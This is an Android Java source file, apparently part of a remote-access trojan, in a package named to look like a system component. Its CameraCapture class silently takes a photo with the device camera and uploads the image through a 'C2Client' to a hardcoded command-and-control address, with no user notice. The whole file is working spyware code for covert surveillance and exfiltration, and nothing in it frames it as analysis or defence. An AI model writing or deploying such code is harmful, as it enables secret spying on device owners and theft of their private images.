package com.system.deviceinfo;

import android.content.Context;
import android.hardware.Camera;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import org.json.JSONObject;
import java.io.ByteArrayOutputStream;

public class CameraCapture {
    
    public static JSONObject takePhoto(Context ctx) {
        JSONObject result = new JSONObject();
        try {
            // 使用旧版Camera API（兼容性更好）
            Camera camera = Camera.open();
            camera.startPreview();
            
            camera.takePicture(null, null, (data, camera1) -> {
                try {
                    C2Client.uploadFile("http://192.168.1.5:5000", 
                        "photo_" + System.currentTimeMillis() + ".jpg", data);
                    result.put("status", "photo_taken");
                    result.put("size", data.length);
                } catch (Exception e) {}
                camera1.release();
            });
            
        } catch (Exception e) {
            try { result.put("error", e.getMessage()); } catch (Exception ex) {}
        }
        return result;
    }
}
